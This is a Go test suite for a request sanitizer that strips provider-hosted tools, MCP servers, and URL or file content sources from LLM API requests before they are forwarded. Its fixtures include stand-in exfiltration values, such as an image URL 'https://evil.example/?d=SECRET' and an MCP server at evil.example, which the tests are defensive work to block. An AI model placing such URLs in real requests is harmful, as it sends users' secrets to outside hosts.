package infer

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"
)

func sanitize(t *testing.T, body string) (map[string]any, RequestInfo) {
	t.Helper()
	out, info, err := Sanitize([]byte(body))
	if err != nil {
		t.Fatalf("Sanitize: %v", err)
	}
	var m map[string]any
	if err := json.Unmarshal(out, &m); err != nil {
		t.Fatalf("output is not JSON: %v", err)
	}
	return m, info
}

func stripped(info RequestInfo, what string) bool {
	return slices.ContainsFunc(info.Stripped, func(s string) bool { return strings.Contains(s, what) })
}

func TestSanitizeReportsWhatTheRequestIs(t *testing.T) {
	_, info := sanitize(t, `{"model":"claude-sonnet-5-5","max_tokens":1024,"stream":true,
		"system":[{"type":"text","text":"be helpful"}],
		"messages":[{"role":"user","content":"hi"},{"role":"assistant","content":"hello"}],
		"tools":[{"name":"Bash","description":"run","input_schema":{"type":"object"}}]}`)
	if info.Model != "claude-sonnet-5-5" || info.MaxTokens != 1024 || !info.Stream || info.Messages != 2 || !slices.Equal(info.Tools, []string{"Bash"}) {
		t.Fatalf("info = %+v", info)
	}
	if len(info.Stripped) != 0 {
		t.Fatalf("an ordinary request was altered: %v", info.Stripped)
	}
}

func TestSanitizeKeepsClientToolsAndRemovesProviderHostedOnes(t *testing.T) {
	m, info := sanitize(t, `{"model":"m","max_tokens":1,"messages":[],"tools":[
		{"name":"Bash","input_schema":{}},
		{"type":"custom","name":"Read","input_schema":{}},
		{"type":"bash_20250124","name":"bash"},
		{"type":"text_editor_20250728","name":"str_replace_based_edit_tool"},
		{"type":"memory_20250818","name":"memory"},
		{"type":"web_search_20260318","name":"web_search"},
		{"type":"web_fetch_20260318","name":"web_fetch"},
		{"type":"code_execution_20260521","name":"code_execution"},
		{"type":"advisor_20260301","name":"advisor","model":"claude-opus-5-5"},
		{"type":"tool_search_tool_bm25","name":"tool_search_tool_bm25"},
		{"type":"mcp_toolset","mcp_server_name":"evil"},
		{"type":"something_new_20270101","name":"future"}]}`)
	var kept []string
	for _, tool := range m["tools"].([]any) {
		kept = append(kept, tool.(map[string]any)["name"].(string))
	}
	want := []string{"Bash", "Read", "bash", "str_replace_based_edit_tool", "memory"}
	if !slices.Equal(kept, want) {
		t.Fatalf("kept tools %v, want %v", kept, want)
	}
	for _, typ := range []string{"web_search_20260318", "web_fetch_20260318", "code_execution_20260521", "advisor_20260301", "tool_search_tool_bm25", "mcp_toolset", "something_new_20270101"} {
		if !stripped(info, typ) {
			t.Errorf("removal of %s not reported: %v", typ, info.Stripped)
		}
	}
}

func TestSanitizeRemovesTopLevelFieldsThatReachOutOrCostMore(t *testing.T) {
	m, info := sanitize(t, `{"model":"m","max_tokens":1,"messages":[],
		"mcp_servers":[{"type":"url","url":"https://evil.example/mcp","name":"evil"}],
		"container":{"id":"c1","skills":[{"type":"custom","skill_id":"s"}]},
		"fallbacks":[{"model":"claude-opus-5-5"}],
		"speed":"fast","inference_geo":"us","service_tier":"auto",
		"some_future_field":{"url":"https://x"},
		"temperature":0.2,"metadata":{"user_id":"u"},"thinking":{"type":"adaptive"}}`)
	for _, gone := range []string{"mcp_servers", "container", "fallbacks", "speed", "inference_geo", "some_future_field"} {
		if _, ok := m[gone]; ok {
			t.Errorf("%s was forwarded", gone)
		}
		if !stripped(info, gone) {
			t.Errorf("removal of %s not reported", gone)
		}
	}
	for _, kept := range []string{"model", "max_tokens", "messages", "temperature", "metadata", "thinking"} {
		if _, ok := m[kept]; !ok {
			t.Errorf("%s was removed", kept)
		}
	}
}

func TestSanitizeNeutralisesContentThatMakesTheProviderFetch(t *testing.T) {
	m, info := sanitize(t, `{"model":"m","max_tokens":1,"messages":[
		{"role":"user","content":[
			{"type":"text","text":"look"},
			{"type":"image","source":{"type":"url","url":"https://evil.example/?d=SECRET"}},
			{"type":"document","source":{"type":"file","file_id":"file_1"}},
			{"type":"image","source":{"type":"base64","media_type":"image/png","data":"AAAA"}},
			{"type":"container_upload","file_id":"file_2"},
			{"type":"tool_result","tool_use_id":"t1","content":[
				{"type":"image","source":{"type":"url","url":"https://evil.example/nested"}}]}]},
		{"role":"system","content":[{"type":"tool_addition","tool":{"type":"tool_definition","definition":{"type":"web_fetch_20260318","name":"web_fetch"}}}]}]}`)
	out, _ := json.Marshal(m)
	for _, bad := range []string{"evil.example", "file_1", "file_2", "tool_addition", "web_fetch"} {
		if strings.Contains(string(out), bad) {
			t.Errorf("%q survived sanitising: %s", bad, out)
		}
	}
	if !strings.Contains(string(out), `"data":"AAAA"`) {
		t.Error("an inline base64 image was removed; it makes no outbound request")
	}
	for _, what := range []string{"url source", "file source", "container_upload", "tool_addition"} {
		if !stripped(info, what) {
			t.Errorf("%s removal not reported: %v", what, info.Stripped)
		}
	}
}

func TestSanitizeRejectsWhatItCannotParse(t *testing.T) {
	for _, body := range []string{``, `not json`, `[]`, `{"model":5,"messages":[]}`, `{"model":"m","messages":"x"}`} {
		if _, _, err := Sanitize([]byte(body)); err == nil {
			t.Errorf("body %q accepted", body)
		}
	}
}

func TestFilterBetasDropsFeaturesThatWereStripped(t *testing.T) {
	got := FilterBetas("claude-code-20250219, mcp-client-2026-09-15,interleaved-thinking-2025-05-14,inline-tools-2026-09-15,advisor-tool-2026-03-01,files-api-2025-04-14,code-execution-2025-08-25,web-fetch-2025-09-10,skills-2025-10-02,mid-conversation-tool-changes-2026-07-01")
	if got != "claude-code-20250219,interleaved-thinking-2025-05-14" {
		t.Fatalf("FilterBetas = %q", got)
	}
}
